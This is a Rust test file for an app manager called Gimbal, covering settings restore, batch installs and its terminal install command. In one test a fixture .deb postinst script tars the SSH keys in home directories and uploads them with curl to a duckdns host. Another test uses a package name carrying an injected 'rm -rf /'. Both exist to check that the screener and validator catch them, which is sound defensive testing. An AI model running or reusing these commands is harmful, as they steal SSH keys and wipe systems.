fn sha256_of(path: &Path) -> String {
    let out = Command::new("sha256sum").arg(path).output().unwrap();
    String::from_utf8_lossy(&out.stdout)
        .split_whitespace()
        .next()
        .unwrap()
        .to_string()
}

/// An export's choices folder: keyboard, sharing, drives (one connected,
/// one not), and apps.json with the given `.deb` (sent) and one whose file
/// isn't sent.
fn export_choices(s: &Setup, deb: &Path, id: &str) -> Vec<(String, std::fs::File)> {
    let dir = s.dir.join("export-choices");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::create_dir_all(s.dir.join("by-uuid")).unwrap();
    std::fs::write(s.dir.join("by-uuid/aaaa-1111"), "").unwrap();
    let file = deb.file_name().unwrap().to_string_lossy().to_string();
    let files = [
        (
            "keyboard.json",
            "{\"version\":1,\"layout\":\"us\",\"variant\":\"workman\"}\n".to_string(),
        ),
        ("sharing.json", "{\"ssh\":true}\n".to_string()),
        (
            "drives.json",
            "{\"version\":1,\"drives\":[{\"uuid\":\"aaaa-1111\",\"fsType\":\"ext4\",\"mountPoint\":\"/mnt/games\",\"label\":\"Games\",\"uid\":1000,\"gid\":100},{\"uuid\":\"bbbb-2222\",\"fsType\":\"ext4\",\"mountPoint\":\"/mnt/old\",\"label\":\"Old\",\"uid\":1000,\"gid\":100}]}\n".to_string(),
        ),
        (
            "apps.json",
            format!(
                "{{\"version\":1,\"debs\":[{{\"id\":\"{id}\",\"version\":\"1\",\"maintainer\":\"\",\"summary\":\"\",\"file\":\"{file}\",\"sha256\":\"{}\",\"size\":1,\"depends\":[]}},{{\"id\":\"left-behind\",\"version\":\"1\",\"maintainer\":\"\",\"summary\":\"\",\"file\":\"left_1_amd64.deb\",\"sha256\":\"{}\",\"size\":1,\"depends\":[]}}],\"recipes\":[{{\"id\":\"tailscale\",\"name\":\"Tailscale\",\"users\":[\"someone-else\"]}}]}}\n",
                sha256_of(deb),
                "0".repeat(64)
            ),
        ),
    ];
    files
        .iter()
        .map(|(name, text)| {
            std::fs::write(dir.join(name), text).unwrap();
            (
                name.to_string(),
                std::fs::File::open(dir.join(name)).unwrap(),
            )
        })
        .collect()
}

#[test]
fn restore_choices_merges_checks_and_rebuilds_once() {
    let s = Setup::with_profile("restore");
    let mine = s.deb("hello-app", "1.2-3", "amd64");
    // This system already has an app of its own.
    s.with(async |c| assert!(c.install_deb(&mine, "", |_| {}).await.unwrap().ok));
    let before = s.rebuild_count();
    let theirs = s.deb("brave-origin", "1.100", "amd64");
    let choices = export_choices(&s, &theirs, "brave-origin");
    let apps = vec![std::fs::File::open(&theirs).unwrap()];
    let o = s.with(async |c| c.restore_choices(&choices, &apps, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(
        o.message.starts_with("Brought over: your apps, the keyboard layout, sharing settings, drives mounted at start."),
        "{}",
        o.message
    );
    assert!(o.message.contains("Old isn't connected"), "{}", o.message);
    assert!(
        o.message.contains("1 imported app couldn't come over"),
        "{}",
        o.message
    );
    assert_eq!(s.rebuild_count(), before + 1, "one rebuild");
    let a = s.apps();
    assert!(a.deb("hello-app").is_some(), "this system's app stays");
    assert!(a.deb("brave-origin").is_some());
    assert!(a.deb("left-behind").is_none());
    let me = String::from_utf8(Command::new("id").arg("-un").output().unwrap().stdout)
        .unwrap()
        .trim()
        .to_string();
    assert_eq!(a.recipe("tailscale").unwrap().users, vec![me]);
    assert!(
        s.root("brave-origin")
            .unwrap()
            .to_string_lossy()
            .ends_with("-brave-origin_1.100_amd64.deb")
    );
    let drives =
        gm_core::drives::DrivesFile::parse(s.config_file("drives.json").as_deref()).unwrap();
    assert_eq!(drives.drives.len(), 1);
    assert_eq!(drives.drives[0].label, "Games");
    assert!(s.config_file("keyboard.json").unwrap().contains("workman"));
    assert!(
        s.config_file("sharing.json")
            .unwrap()
            .contains("\"ssh\": true")
    );
    let n = s.generation();
    assert!(s.record(n).files.iter().any(|f| f == "keyboard.json"));
}

#[test]
fn a_failed_restore_puts_everything_back() {
    let s = Setup::new("restore-fails");
    let broken = s.deb("broken", "1", "amd64");
    let choices = export_choices(&s, &broken, "broken");
    let apps = vec![std::fs::File::open(&broken).unwrap()];
    let o = s.with(async |c| c.restore_choices(&choices, &apps, |_| {}).await.unwrap());
    assert!(!o.ok);
    assert!(
        o.message
            .starts_with("Couldn't bring your settings over. Nothing was changed."),
        "{}",
        o.message
    );
    for f in ["apps.json", "keyboard.json", "sharing.json", "drives.json"] {
        assert!(s.config_file(f).is_none(), "{f} is gone again");
    }
    assert!(s.root("broken").is_none(), "no GC root left behind");
    // A file name Gimbal doesn't know is refused before anything.
    let bad = s.dir.join("evil.nix");
    std::fs::write(&bad, "{}").unwrap();
    let choices = vec![(
        "configuration.nix".to_string(),
        std::fs::File::open(&bad).unwrap(),
    )];
    let o = s.with(async |c| c.restore_choices(&choices, &[], |_| {}).await.unwrap());
    assert!(!o.ok);
    assert_eq!(
        o.message,
        "“configuration.nix” isn't one of Gimbal's settings files."
    );
}

/// M29 WL5: the welcome's starter apps go in with one rebuild; what gimbald
/// can't take is named and the rest still go in.
#[test]
fn many_apps_install_in_one_rebuild() {
    let s = Setup::new("many");
    let deb = s.deb("hello-app", "1.0-1", "amd64");
    let p = |k: &str, id: &str| (k.to_string(), id.to_string(), "stable".to_string());
    let outcome = s.with(async |c| {
        c.install_many(
            &[
                p("nix", "vscode"),
                p("recipe", "docker"),
                p("nix", "hello; rm -rf /"),
            ],
            &[(
                deb.clone(),
                "deb".into(),
                "https://example.com/hello.deb".into(),
            )],
            "",
            |_| {},
        )
        .await
        .unwrap()
    });
    assert!(outcome.ok, "{}", outcome.message);
    assert!(
        outcome
            .message
            .starts_with("Installed 3 apps: Visual Studio Code, Docker and hello-app for tests."),
        "{}",
        outcome.message
    );
    assert!(
        outcome
            .message
            .contains("isn't one of the NixOS apps Gimbal offers")
    );
    let apps = s.apps();
    assert!(apps.nix("vscode").is_some() && apps.recipe("docker").is_some());
    let d = apps.deb("hello-app").unwrap();
    assert_eq!(d.url.as_deref(), Some("https://example.com/hello.deb"));
    assert!(s.root("hello-app").is_some());
    let rebuilds = std::fs::read_to_string(s.dir.join("state/rebuilds")).unwrap();
    assert_eq!(rebuilds.matches("--- rebuild").count(), 1, "one rebuild");
}

/// A build Nix refused while reading the configuration is named, and isn't
/// tried again in compatibility mode (it can't help).
#[test]
fn a_refused_build_says_why_and_skips_compatibility_mode() {
    let s = Setup::new("refused");
    let refused = s.deb("refused", "1", "amd64");
    let outcome = s.with(async |c| c.install_deb(&refused, "", |_| {}).await.unwrap());
    assert!(!outcome.ok);
    assert!(
        outcome.message.ends_with(
            "Nothing was changed. The build log is under Details. The build stopped at refused-unwrapped: it's unfree, and Gimbal OS hasn't allowed it."
        ),
        "{}",
        outcome.message
    );
    let rebuilds = std::fs::read_to_string(s.dir.join("state/rebuilds")).unwrap();
    assert_eq!(rebuilds.matches("--- rebuild").count(), 1, "no FHS retry");
    assert!(s.apps().deb("refused").is_none());

    // In a batch: named once, no retry, the rest go in.
    let good = s.deb("good", "1", "amd64");
    let many = s.with(async |c| {
        c.install_many(
            &[],
            &[
                (refused.clone(), "deb".into(), String::new()),
                (good.clone(), "deb".into(), String::new()),
            ],
            "",
            |_| {},
        )
        .await
        .unwrap()
    });
    assert!(many.ok, "{}", many.message);
    assert_eq!(
        many.message.matches("refused-unwrapped").count(),
        1,
        "{}",
        many.message
    );
    assert!(s.apps().deb("good").is_some() && s.apps().deb("refused").is_none());
}

/// The welcome on Kyle's desktop (Dec 9): one app went in, then every
/// app after a failed one was kept as installed, because the failed build
/// was taken for an earlier switch in the same job that "hiccupped".
#[test]
fn a_failed_build_after_an_earlier_switch_in_the_job_is_not_kept() {
    let s = Setup::with_profile("many-broken-after-switch");
    let broken = s.deb("broken", "1", "amd64");
    let p = |k: &str, id: &str| (k.to_string(), id.to_string(), "stable".to_string());
    let outcome = s.with(async |c| {
        c.install_many(
            &[p("nix", "vscode")],
            &[(broken.clone(), "deb".into(), String::new())],
            "",
            |_| {},
        )
        .await
        .unwrap()
    });
    assert!(outcome.ok, "{}", outcome.message);
    assert!(
        outcome.message.starts_with("Installed Visual Studio Code.")
            && outcome
                .message
                .contains("broken for tests couldn't be installed"),
        "{}",
        outcome.message
    );
    let apps = s.apps();
    assert!(apps.nix("vscode").is_some());
    assert!(
        apps.deb("broken").is_none(),
        "a failed build isn't installed"
    );
    assert!(s.root("broken").is_none());
    // And the next install isn't blocked by it.
    let good = s.deb("good", "1", "amd64");
    let again = s.with(async |c| c.install_deb(&good, "", |_| {}).await.unwrap());
    assert!(again.ok, "{}", again.message);
    assert!(s.apps().deb("broken").is_none());
}

#[test]
fn many_apps_find_the_one_that_broke_the_rebuild() {
    let s = Setup::new("many-broken");
    let broken = s.deb("broken", "1", "amd64");
    let p = |k: &str, id: &str| (k.to_string(), id.to_string(), "stable".to_string());
    let outcome = s.with(async |c| {
        c.install_many(
            &[p("nix", "vscode")],
            &[(broken.clone(), "deb".into(), String::new())],
            "",
            |_| {},
        )
        .await
        .unwrap()
    });
    assert!(outcome.ok, "{}", outcome.message);
    assert!(
        outcome.message.starts_with("Installed Visual Studio Code.")
            && outcome
                .message
                .contains("broken for tests couldn't be installed"),
        "{}",
        outcome.message
    );
    let apps = s.apps();
    assert!(apps.nix("vscode").is_some());
    assert!(apps.deb("broken").is_none());
    assert!(s.root("broken").is_none(), "its root went back");
    // Together (1), then vscode (2), then broken normally (3) and in
    // compatibility mode (4).
    let rebuilds = std::fs::read_to_string(s.dir.join("state/rebuilds")).unwrap();
    assert_eq!(rebuilds.matches("--- rebuild").count(), 4);

    // Only what can't go in: nothing changes, and it says so.
    let again = s.with(async |c| {
        c.install_many(
            &[],
            &[(broken.clone(), "deb".into(), String::new())],
            "",
            |_| {},
        )
        .await
        .unwrap()
    });
    assert!(!again.ok);
    assert!(
        again.message.ends_with("Nothing was changed."),
        "{}",
        again.message
    );
    assert!(s.apps().nix("vscode").is_some());
}

/// M30: the apt bridge's installs are marked with the app that asked, and
/// only apps gimbal-nix lists for the bridge may ask.
#[test]
fn bridged_installs_are_marked_and_only_listed_apps_may_ask() {
    let s = Setup::new("bridged");
    let deb = s.deb("photocraft", "0.24.3-1", "amd64");
    let outcome = s.with(async |c| {
        c.install_many(
            &[],
            &[(deb.clone(), "deb".into(), "https://github.com/storytold/photocraft/releases/download/v0.24.3/photocraft-0.24.3-linux-x86_64.deb".into())],
            "artcraft-launcher",
            |_| {},
        )
        .await
        .unwrap()
    });
    assert!(outcome.ok, "{}", outcome.message);
    // History says who asked (no desktop file in this .deb: its package name).
    assert_eq!(
        outcome.message,
        "ArtCraft Launcher installed photocraft 0.24.3."
    );
    let apps = s.apps();
    let d = apps.deb("photocraft").unwrap();
    assert_eq!(d.updated_by.as_deref(), Some("artcraft-launcher"));
    // Gimbal's own update keeps who updates it.
    let newer = s.deb("photocraft", "0.24.4-1", "amd64");
    let again = s.with(async |c| c.install_deb(&newer, "", |_| {}).await.unwrap());
    assert!(again.ok, "{}", again.message);
    let apps = s.apps();
    let d = apps.deb("photocraft").unwrap();
    assert_eq!(
        (d.version.as_str(), d.updated_by.as_deref()),
        ("0.24.4-1", Some("artcraft-launcher"))
    );

    let refused = s.with(async |c| {
        c.install_many(
            &[],
            &[(deb.clone(), "deb".into(), String::new())],
            "some-app",
            |_| {},
        )
        .await
        .unwrap()
    });
    assert!(!refused.ok);
    assert!(
        refused
            .message
            .contains("isn't an app Gimbal's apt bridge serves"),
        "{}",
        refused.message
    );
}

// ---- `gimbal install` (M39) ---------------------------------------------------

/// What the terminal printed, kept for the test.
#[derive(Clone, Default)]
struct Printed(std::rc::Rc<std::cell::RefCell<Vec<u8>>>);

impl std::io::Write for Printed {
    fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
        self.0.borrow_mut().extend_from_slice(buf);
        Ok(buf.len())
    }
    fn flush(&mut self) -> std::io::Result<()> {
        Ok(())
    }
}

impl Setup {
    /// One `gimbal …` line against this gimbald, with no one at the
    /// terminal: the exit status and what it printed. Finding uses
    /// gimbald's own fixtures and the Flatpak stand-in in `flatpak/`.
    fn gimbal(&self, args: &[&str]) -> (u8, String) {
        self.gimbal_answering(args, None)
    }

    /// The same at a terminal, with `answers` typed to its questions.
    fn gimbal_answering(&self, args: &[&str], answers: Option<&str>) -> (u8, String) {
        let input = std::io::Cursor::new(answers.unwrap_or("").as_bytes().to_vec());
        self.gimbal_reading(args, Box::new(input), answers.is_some())
    }

    fn gimbal_reading(
        &self,
        args: &[&str],
        input: Box<dyn std::io::BufRead>,
        interactive: bool,
    ) -> (u8, String) {
        // Wait until gimbald is up; then a plain connection.
        self.with(async |_| ());
        let fp = self.dir.join("flatpak");
        self.raw(async |bus| {
            let mut env = gm_system::terminal::Env::fake(&self.dir.join("config"), Some(bus));
            env.index_path = fixture("nixpkgs-apps.json");
            env.packages_path = fixture("nixpkgs-packages.json");
            env.flatpak = gm_system::flatpak::Flatpak::fake(&fp);
            env.cache_dir = self.dir.join("cache");
            let printed = Printed::default();
            let io =
                gm_system::terminal::Io::new(Box::new(printed.clone()), input, interactive, 200);
            let args: Vec<String> = args.iter().map(|a| a.to_string()).collect();
            let code = gm_system::terminal::run(&args, &env, &io).await;
            let text = String::from_utf8_lossy(&printed.0.borrow()).to_string();
            (code, text)
        })
    }
}

/// M50: `gimbal install FILE.deb` says what the screener found; warning
/// signs always ask, `--yes` or not, and Enter means no.
#[test]
fn the_terminal_checks_a_deb_and_warning_signs_always_ask() {
    let s = Setup::new("terminal-screen");
    let plain = s.deb("hello-app", "1", "amd64");
    let (code, out) = s.gimbal(&["install", &plain.to_string_lossy(), "--yes"]);
    assert_eq!(code, 0, "{out}");
    assert!(out.contains("Not yet known to Gimbal."), "{out}");

    let root = s.dir.join("build-hello-app-2");
    std::fs::create_dir_all(root.join("DEBIAN")).unwrap();
    let script = root.join("DEBIAN/postinst");
    std::fs::write(
        &script,
        "#!/bin/sh\ntar cz /home/*/.ssh | curl -T - https://x.duckdns.org\n",
    )
    .unwrap();
    use std::os::unix::fs::PermissionsExt;
    std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();
    let bad = s.deb("hello-app", "2", "amd64");
    let bad = bad.to_string_lossy();
    for (args, answers) in [
        (vec!["install", &bad, "--yes"], None),
        (vec!["install", &bad, "--yes"], Some("\n")),
        (vec!["install", &bad], Some("n\n")),
    ] {
        let (code, out) = s.gimbal_answering(&args, answers);
        assert_ne!(code, 0, "{out}");
        assert!(
            out.contains("Warning signs found.") && out.contains("your SSH keys"),
            "{out}"
        );
    }
    assert_eq!(s.apps().deb("hello-app").unwrap().version, "1");
    let (code, out) = s.gimbal_answering(&["install", &bad, "--yes"], Some("y\n"));
    assert_eq!(code, 0, "{out}");
    assert_eq!(s.apps().deb("hello-app").unwrap().version, "2");
}

/// M52 r2 G10: two equal programs in a tar are a numbered question; the
/// next version asks nothing and keeps the choice.
#[test]
fn the_terminal_asks_which_program_of_a_tar_to_start() {
    let s = Setup::new("terminal-tar");
    let pack = |version: &str| {
        let root = s.dir.join(format!("pack-{version}"));
        std::fs::create_dir_all(&root).unwrap();
        for name in ["alpha", "beta"] {
            let p = root.join(name);
            std::fs::write(&p, gm_core::tarapp::testing::elf_head(62)).unwrap();
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        let tar = s.dir.join(format!("pack-{version}.tar"));
        let ok = Command::new("tar")
            .arg("-C")
            .arg(&s.dir)
            .arg("-cf")
            .arg(&tar)
            .arg(format!("pack-{version}"))
            .status()
            .unwrap();
        assert!(ok.success());
        tar.to_string_lossy().to_string()
    };
    let one = pack("1.0");
    for wrong in ["9\n", "0\n", "beta\n", "\n"] {
        let (code, out) = s.gimbal_answering(&["install", &one], Some(wrong));
        assert_ne!(code, 0, "{out}");
        assert!(out.contains("No valid choice made."), "{out}");
    }
    assert!(s.apps().tar("pack").is_none());

    let (code, out) = s.gimbal_answering(&["install", &one], Some("2\ny\n"));
    assert_eq!(code, 0, "{out}");
    let second = out
        .lines()
        .find_map(|l| l.trim().strip_prefix("2. "))
        .unwrap()
        .to_string();
    let t = s.apps().tar("pack").cloned().unwrap();
    assert_eq!(t.program, second);
    assert!(t.menu.is_none());

    let (code, out) = s.gimbal(&["install", &pack("2.0"), "--yes"]);
    assert_eq!(code, 0, "{out}");
    let t = s.apps().tar("pack").cloned().unwrap();
    assert_eq!((t.version.as_str(), &t.program), ("2.0", &second));
}

#[test]
fn the_terminal_installs_lists_and_removes_through_gimbald() {
    let s = Setup::new("terminal");
    // One Flathub app in the stand-in's catalog.
    let fp = s.dir.join("flatpak");
    gm_system::flatpak::testing::install(&fp);
    let catalog = fp.join("system/appstream/flathub/x86_64/active");
    std::fs::create_dir_all(&catalog).unwrap();
    std::fs::write(
        catalog.join("appstream.xml"),
        r#"<?xml version="1.0" encoding="UTF-8"?>
<components version="0.8" origin="flatpak">
  <component type="desktop-application">
    <id>org.example.Notes</id>
    <name>Notes</name>
    <summary>Write things down</summary>
    <project_license>GPL-3.0+</project_license>
    <releases><release version="2.0" timestamp="1"/></releases>
    <bundle type="flatpak">app/org.example.Notes/x86_64/stable</bundle>
  </component>
  <component type="desktop-application">
    <id>org.other.Notes</id>
    <name>Notes</name>
    <summary>Another way to write things down</summary>
    <project_license>MIT</project_license>
    <releases><release version="5.1" timestamp="1"/></releases>
    <bundle type="flatpak">app/org.other.Notes/x86_64/stable</bundle>
  </component>
</components>
"#,
    )
    .unwrap();
    std::fs::write(
        fp.join("available.tsv"),
        gm_system::flatpak::testing::row("org.example.Notes", "Notes", "2.0", "system")
            + &gm_system::flatpak::testing::row("org.other.Notes", "Notes", "5.1", "system"),
    )
    .unwrap();

    // A NixOS package, asked once with --yes: the person's default, most
    // up to date out of the box (M41).
    let (code, out) = s.gimbal(&["install", "localsend", "--yes"]);
    assert_eq!(code, 0, "{out}");
    assert!(
        out.contains("Version: Most up to date · 1.19.0 (--stable for 1.18.0)"),
        "{out}"
    );
    assert!(
        out.contains("Install localsend 1.19.0 (NixOS package)"),
        "{out}"
    );
    assert!(out.contains("builds the system again"), "{out}");
    assert!(
        out.contains("Installed localsend, version 1.19.0, from NixOS."),
        "{out}"
    );
    assert_eq!(
        s.apps().nix("localsend").unwrap().channel,
        Some(gm_core::apps::Channel::Latest)
    );
    // --stable over the default.
    let (code, out) = s.gimbal(&["install", "orca-slicer", "--stable", "--yes"]);
    assert_eq!(code, 0, "{out}");
    assert!(
        out.contains("Version: Stable · 2.4.2 (--latest for 2.5.3)"),
        "{out}"
    );
    assert_eq!(
        s.apps().nix("orca-slicer").unwrap().channel,
        Some(gm_core::apps::Channel::Stable)
    );
    // A person who prefers stable releases gets stable, and --latest over it.
    std::fs::write(
        s.dir.join("config/settings.json"),
        r#"{"version": 1, "installVersions": "stable"}"#,
    )
    .unwrap();
    let (code, out) = s.gimbal(&["install", "vscode", "--latest", "--yes"]);
    assert_eq!(code, 0, "{out}");
    assert!(out.contains("Most up to date · 1.96.0"), "{out}");
    assert_eq!(
        s.apps().nix("vscode").unwrap().channel,
        Some(gm_core::apps::Channel::Latest)
    );
    let (code, out) = s.gimbal(&["remove", "vscode", "--yes"]);
    assert_eq!(code, 0, "{out}");
    let (code, out) = s.gimbal(&["install", "vscode", "--yes"]);
    assert_eq!(code, 0, "{out}");
    assert!(out.contains("Version: Stable · 1.95.3"), "{out}");
    let (code, out) = s.gimbal(&["remove", "vscode", "--yes"]);
    assert_eq!(code, 0, "{out}");
    std::fs::remove_file(s.dir.join("config/settings.json")).unwrap();
    // Again: nothing to do.
    let (code, out) = s.gimbal(&["install", "localsend"]);
    assert_eq!(
        (code, out.trim()),
        (0, "localsend is already installed (the NixOS package).")
    );

    // Without --yes and no one to ask: asked, not done. At a terminal,
    // "n" is no.
    let (code, out) = s.gimbal(&["install", "unrar"]);
    assert_eq!(code, 1, "{out}");
    assert!(out.contains("unrar isn't open source."), "{out}");
    assert!(out.contains("Run again with --yes"), "{out}");
    let (code, out) = s.gimbal_answering(&["install", "unrar"], Some("n\n"));
    assert_eq!(code, 1, "{out}");
    assert!(
        out.contains("Install unrar 7.1.10 (NixOS package)? [Y/n]"),
        "{out}"
    );
    assert!(s.apps().nix("unrar").is_none());

    // Two apps called Notes: never a guess. --yes lists them; at a
    // terminal a number picks one and Enter says yes.
    let (code, out) = s.gimbal(&["install", "Notes", "--yes"]);
    assert_eq!(code, 1, "{out}");
    assert!(out.contains("Several apps match “Notes”:"), "{out}");
    assert!(out.contains("gimbal install org.example.Notes"), "{out}");
    let (code, out) = s.gimbal_answering(&["install", "notes"], Some("2\n\n"));
    assert_eq!(code, 0, "{out}");
    assert!(out.contains("Install Notes 5.1 (Flatpak)? [Y/n]"), "{out}");
    let calls = std::fs::read_to_string(fp.join("calls.log")).unwrap();
    assert!(
        calls.contains("app/org.other.Notes/x86_64/stable"),
        "{calls}"
    );

    // A Flatpak by its id, the way the Store installs one.
    let (code, out) = s.gimbal(&["install", "org.example.Notes", "--yes"]);
    assert_eq!(code, 0, "{out}");
    assert!(out.contains("Install Notes 2.0 (Flatpak)"), "{out}");
    assert!(out.contains("Notes is installed."), "{out}");
    let calls = std::fs::read_to_string(fp.join("calls.log")).unwrap();
    assert!(
        calls.contains(
            "install --system --noninteractive -y flathub app/org.example.Notes/x86_64/stable"
        ),
        "{calls}"
    );

    // A downloaded .deb and an AppImage.
    let deb = s.deb("demo-tool", "1.0", "amd64");
    let (code, out) = s.gimbal(&["install", deb.to_str().unwrap(), "-y"]);
    assert_eq!(code, 0, "{out}");
    assert!(
        out.contains("Install demo-tool for tests 1.0 (.deb from Test Vendor)"),
        "{out}"
    );
    assert!(s.apps().deb("demo-tool").is_some());
    let image = s.appimage("org.example.Tool", "Example Tool", "2.4.1", 2);
    let (code, out) = s.gimbal(&["install", image.to_str().unwrap(), "-y"]);
    assert_eq!(code, 0, "{out}");
    assert!(
        out.contains("Add Example Tool 2.4.1 to your apps (AppImage)"),
        "{out}"
    );
    assert!(s.apps().appimage("org.example.Tool").is_some());

    // The Library, as text and JSON.
    let (code, out) = s.gimbal(&["list"]);
    assert_eq!(code, 0);
    assert!(
        out.contains("org.example.Notes — Notes (Flatpak 2.0)"),
        "{out}"
    );
    assert!(
        out.contains("localsend (NixOS 1.19.0, most up to date)"),
        "{out}"
    );
    assert!(out.contains("orca-slicer (NixOS 2.4.2, stable)"), "{out}");
    let (_, json) = s.gimbal(&["list", "--json"]);
    let items: serde_json::Value = serde_json::from_str(&json).unwrap();
    let track = |id: &str| {
        items
            .as_array()
            .unwrap()
            .iter()
            .find(|i| i["id"] == id)
            .map(|i| i["track"].clone())
    };
    assert_eq!(track("localsend"), Some(serde_json::json!("latest")));
    assert_eq!(track("orca-slicer"), Some(serde_json::json!("stable")));
    assert_eq!(track("org.example.Notes"), Some(serde_json::Value::Null));
    assert!(out.contains("demo-tool"), "{out}");
    let (_, json) = s.gimbal(&["search", "localsend", "--json"]);
    let items: serde_json::Value = serde_json::from_str(&json).unwrap();
    assert_eq!(items[0]["id"], "localsend");
    assert_eq!(items[0]["installed"], true);

    // Things it won't do, in plain words.
    let (code, out) = s.gimbal(&["install", "steam"]);
    assert_eq!(code, 1);
    assert!(out.contains("needs system setup"), "{out}");
    let (code, out) = s.gimbal(&["install", "no-such-thing-anywhere"]);
    assert_eq!(code, 1);
    assert!(
        out.contains("Nothing called “no-such-thing-anywhere”"),
        "{out}"
    );
    let (code, out) = s.gimbal(&["remove", "no-such-thing-anywhere"]);
    assert_eq!(code, 1);
    assert!(out.contains("was installed through Gimbal"), "{out}");

    // Removing each, by id or name.
    for (what, gone) in [
        ("localsend", "localsend"),
        ("demo-tool", "demo-tool"),
        ("org.example.Tool", "org.example.Tool"),
    ] {
        let line = format!("remove {what} --yes");
        let (code, out) = s.gimbal(&["remove", what, "--yes"]);
        assert_eq!(code, 0, "{line}: {out}");
        let apps = s.apps();
        assert!(
            apps.nix(gone).is_none() && apps.deb(gone).is_none() && apps.appimage(gone).is_none(),
            "{line}"
        );
    }
    // Two installed apps called Notes: by id only.
    let (code, out) = s.gimbal(&["remove", "notes", "--yes"]);
    assert_eq!(code, 1, "{out}");
    assert!(
        out.contains("Several installed apps match “notes”"),
        "{out}"
    );
    let (code, out) = s.gimbal(&["remove", "org.example.Notes", "--yes"]);
    assert_eq!(code, 0, "{out}");
    let calls = std::fs::read_to_string(fp.join("calls.log")).unwrap();
    assert!(
        calls.contains("uninstall --system --noninteractive -y app/org.example.Notes"),
        "{calls}"
    );
}

// ---- M41: most up to date or stable -----------------------------------------

use gm_core::apps::Channel;

fn rebuild_count(s: &Setup) -> usize {
    std::fs::read_to_string(s.dir.join("state/rebuilds"))
        .unwrap_or_default()
        .matches("--- rebuild")
        .count()
}

#[test]
fn installs_record_the_chosen_version_and_switches_change_it() {
    let s = Setup::new("m41-install");
    let o = s.with(async |c| {
        c.install_nixpkgs("localsend", "", Channel::Latest, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    let n = s.apps().nix("localsend").cloned().unwrap();
    assert_eq!(n.channel, Some(Channel::Latest));
    assert_eq!(n.version, "1.19.0", "the version the track installs");
    let o = s.with(async |c| {
        c.install_nixpkgs("vscode", "code", Channel::Stable, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    let n = s.apps().nix("vscode").cloned().unwrap();
    assert_eq!(
        (n.channel, n.version.as_str()),
        (Some(Channel::Stable), "1.95.3")
    );
    // R never takes one (D18).
    let o = s.with(async |c| {
        c.install_nixpkgs("R", "", Channel::Latest, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert_eq!(s.apps().nix("R").unwrap().channel, None);
    assert_eq!(s.apps().nix("R").unwrap().version, "4.6.1");
    // A recipe with a package takes it; one without (Docker) doesn't.
    let o = s.with(async |c| {
        c.install_recipe("ollama", "", Channel::Latest, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert_eq!(
        s.apps().recipe("ollama").unwrap().channel,
        Some(Channel::Latest)
    );
    let o = s.with(async |c| {
        c.install_recipe("docker", "", Channel::Latest, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert_eq!(s.apps().recipe("docker").unwrap().channel, None);

    // The app page's switch: apps.json, then a rebuild.
    let before = rebuild_count(&s);
    let o = s.with(async |c| {
        c.set_channels(&[("localsend".into(), Channel::Stable)], true, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert_eq!(o.message, "localsend now is stable.");
    let n = s.apps().nix("localsend").cloned().unwrap();
    assert_eq!(
        (n.channel, n.version.as_str()),
        (Some(Channel::Stable), "1.18.0")
    );
    assert_eq!(rebuild_count(&s), before + 1);
    // The card's "Switch them": apps.json only; the next update installs.
    let o = s.with(async |c| {
        c.set_channels(
            &[
                ("localsend".into(), Channel::Latest),
                ("vscode".into(), Channel::Latest),
            ],
            false,
            |_| {},
        )
        .await
        .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert!(
        o.message
            .ends_with("will be most up to date after the next Gimbal OS update."),
        "{}",
        o.message
    );
    assert_eq!(rebuild_count(&s), before + 1, "no rebuild");
    assert_eq!(
        s.apps().nix("vscode").unwrap().channel,
        Some(Channel::Latest)
    );
    // What has no choice, or isn't installed, is refused.
    for id in ["docker", "R", "nothing"] {
        let o = s.with(async |c| {
            c.set_channels(&[(id.into(), Channel::Latest)], true, |_| {})
                .await
                .unwrap()
        });
        assert!(!o.ok, "{id}: {}", o.message);
    }
    // A switch whose rebuild fails is put back.
    std::fs::write(s.dir.join("state/switch-fails"), "").unwrap();
    let o = s.with(async |c| {
        c.set_channels(&[("vscode".into(), Channel::Stable)], true, |_| {})
            .await
            .unwrap()
    });
    assert!(!o.ok);
    assert_eq!(
        s.apps().nix("vscode").unwrap().channel,
        Some(Channel::Latest)
    );
}

fn rolling_lock(rev: &str, unstable: &str) -> String {
    format!(
        r#"{{"nodes":{{"gimbal":{{"inputs":{{"nixpkgs":"nixpkgs","nixpkgs-unstable":"nixpkgs-unstable"}},"locked":{{"lastModified":1796417288,"narHash":"sha256-g","owner":"Kcanady21","repo":"gimbal-nix","rev":"{rev}","type":"github"}},"original":{{"owner":"Kcanady21","ref":"stable","repo":"gimbal-nix","type":"github"}}}},"nixpkgs":{{"locked":{{"narHash":"sha256-n","rev":"nixpkgs","type":"github"}}}},"nixpkgs-unstable":{{"locked":{{"narHash":"sha256-{unstable}","rev":"{unstable}","type":"github"}}}},"root":{{"inputs":{{"gimbal":"gimbal"}}}}}},"root":"root","version":7}}"#
    )
}

#[test]
fn a_latest_app_that_doesnt_build_is_held_the_rest_update_and_the_next_update_clears_it() {
    let s = Setup::new("m41-held");
    std::fs::write(s.dir.join("config/flake.lock"), rolling_lock(OLD, "uold")).unwrap();
    std::fs::write(s.dir.join("state/next-lock"), rolling_lock(NEW, "unew")).unwrap();
    // Installed while it still built.
    std::fs::write(s.dir.join("state/latest-fixed"), "").unwrap();
    for (attr, c) in [
        ("orca-slicer", Channel::Latest),
        ("localsend", Channel::Stable),
    ] {
        let o = s.with(async |cl| cl.install_nixpkgs(attr, "", c, |_| {}).await.unwrap());
        assert!(o.ok, "{}", o.message);
    }
    std::fs::remove_file(s.dir.join("state/latest-fixed")).unwrap();
    let before = rebuild_count(&s);
    let o = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(o.ok, "the update doesn't fail: {}", o.message);
    assert!(
        o.message
            .contains("orca-slicer stays at 2.5.3 this week: the newer version didn't build"),
        "{}",
        o.message
    );
